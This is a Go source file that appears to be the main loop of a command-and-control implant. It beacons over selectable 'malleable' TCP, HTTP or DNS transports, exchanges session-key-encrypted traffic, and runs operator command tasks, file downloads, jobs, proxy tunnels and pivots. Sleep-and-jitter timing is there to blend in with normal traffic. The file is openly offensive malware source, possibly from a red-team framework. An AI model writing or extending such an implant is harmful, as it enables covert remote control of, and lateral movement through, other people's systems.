package main

import (
	"flag"
	"log"
	"time"
)

var defaultTransport = transportTCP

func main() {
	transport := flag.String("transport", defaultTransport, "OpenMalleableHTTP, OpenMalleableTCP, or OpenMalleableDNS")
	flag.Parse()
	if err := agentMain(*transport); err != nil {
		log.Fatal(err)
	}
}

func agentMain(transport string) error {
	cfg, err := loadConfig(nil, transport)
	if err != nil {
		return err
	}
	a, err := newAgent(cfg)
	if err != nil {
		return err
	}
	conn := createConnector(transport)
	beat := a.buildBeat()
	if err := conn.SetProfile(cfg, beat); err != nil {
		return err
	}
	out := newWirePacker()
	out.Pack32(0)
	for a.isActive() {
		if !conn.WaitForConnection() {
			continue
		}
		for conn.IsConnected() && a.isActive() {
			if out.Size() > 4 {
				out.Set32(0, uint32(out.Size()))
				conn.Exchange(out.Bytes(), a.sessionKey)
				out.Clear()
				out.Pack32(0)
			} else {
				conn.Exchange(nil, a.sessionKey)
			}
			recv := conn.RecvData()
			hasResponse := len(recv) > 0
			if a.hasPendingSessionKey && hasResponse {
				a.applyPendingSessionKey()
				conn.UpdateSessionKey(a.sessionKey)
			}
			if hasResponse {
				a.commander.ProcessCommandTasks(recv, out, conn)
			}
			conn.RecvClear()
			a.downloader.ProcessDownloads(out)
			a.jober.ProcessJobs(out)
			a.proxyfire.ProcessTunnels(out)
			a.pivotter.ProcessPivots(out)
			if a.isActive() {
				hasOutput := out.Size() >= 8
				conn.Sleep(a.workingSleepSeconds(), cfg.SleepDelay, cfg.JitterDelay, hasOutput)
			}
		}
		if !a.isActive() && conn.IsConnected() {
			a.commander.Exit(out)
			out.Set32(0, uint32(out.Size()))
			conn.Exchange(out.Bytes(), a.sessionKey)
			conn.RecvClear()
			for flushAttempt := 0; conn.HasPendingOutput() && flushAttempt < 60; flushAttempt++ {
				time.Sleep(500 * time.Millisecond)
				conn.Exchange(nil, a.sessionKey)
				conn.RecvClear()
			}
		}
		conn.Disconnect()
	}
	return conn.Close()
}

func createConnector(transport string) connector {
	switch transport {
	case transportTCP:
		return newTCPConnector()
	case transportHTTP:
		return newHTTPConnector()
	case transportDNS:
		return newDNSConnector()
	default:
		return &unsupportedConnector{name: transport}
	}
}
